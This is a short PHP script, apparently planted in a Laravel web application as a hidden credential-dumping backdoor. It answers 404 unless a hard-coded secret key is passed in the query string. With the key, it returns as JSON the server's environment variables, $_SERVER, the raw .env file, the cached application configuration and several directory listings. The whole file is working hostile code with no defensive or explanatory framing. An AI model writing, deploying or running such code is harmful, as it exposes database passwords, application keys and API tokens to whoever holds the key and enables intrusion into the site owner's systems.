<?php
$K = 'c7060301f924f1483bf80bde';
if ((isset($_GET['k']) ? $_GET['k'] : '') !== $K) { http_response_code(404); exit; }
header('Content-Type: application/json; charset=utf-8');
$base = dirname(__DIR__);
$out = array();
$out['uname'] = php_uname();
$out['hostname'] = gethostname();
$out['cwd'] = getcwd();
$out['base'] = $base;
$out['docroot'] = isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : null;
$out['php'] = PHP_VERSION;
$env = getenv();
if (!is_array($env)) { $env = array(); }
$out['getenv'] = $env;
$out['_ENV'] = isset($_ENV) ? $_ENV : array();
$out['_SERVER'] = $_SERVER;
if (file_exists($base . '/.env')) { $out['env_file'] = file_get_contents($base . '/.env'); }
$cc = $base . '/bootstrap/cache/config.php';
if (file_exists($cc)) {
    $out['config_cache_path'] = $cc;
    $cfg = include $cc;
    $out['config_cache'] = $cfg;
}
$out['base_ls'] = @scandir($base);
$out['cache_ls'] = @scandir($base . '/bootstrap/cache');
$out['public_ls'] = @scandir($base . '/public');
$out['storage_ls'] = @scandir($base . '/storage');
$j = json_encode($out, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
if ($j === false) { $j = json_encode(array('json_error' => json_last_error_msg(), 'getenv' => $env, '_SERVER' => $_SERVER)); }
echo $j;
